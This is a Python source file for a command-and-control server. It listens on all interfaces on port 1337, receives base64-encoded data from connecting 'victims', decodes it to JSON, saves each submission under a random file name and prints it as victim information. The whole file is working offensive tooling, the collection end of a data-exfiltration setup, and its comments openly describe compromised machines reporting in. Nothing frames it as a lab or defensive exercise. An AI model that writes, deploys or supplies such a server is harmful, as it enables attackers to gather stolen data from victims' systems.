# c2-server/c2-server.py
import socket
import base64
import base64
import random
import string
import os

# Create TCP socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)

# Listen on ALL interfaces (not just localhost) so victims from other machines can connect
s.bind(("0.0.0.0", 1337))
s.listen(10)

print("C2 Server listening on 0.0.0.0:1337 ...")

while True:
    try:
        client_socket, client_addr = s.accept()
        print(f"[+] Connection from {client_addr}")

        # Receive data (increase buffer if needed)
        data = client_socket.recv(16384)
        if not data:
            print("[-] Empty data received")
            client_socket.close()
            continue

        # Decode base64 → JSON string
        try:
            decoded_json = base64.b64decode(data).decode("utf-8")
        except Exception as e:
            print(f"[-] Base64 decode failed: {e}")
            client_socket.close()
            continue

        # Generate random filename (10 lowercase letters + .json)
        random_name = ''.join(random.choices(string.ascii_lowercase, k=10)) + ".json"
        save_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), random_name)

        # Save to disk
        with open(save_path, "w", encoding="utf-8") as f:
            f.write(decoded_json)

        print(f"[+] Data saved → {save_path}")
        print(f"[+] Victim info:\n{decoded_json}\n{'-'*60}")

        client_socket.close()

    except KeyboardInterrupt:
        print("\nShutting down C2 server...")
        break
    except Exception as e:
        print(f"[!] Error: {e}")

s.close()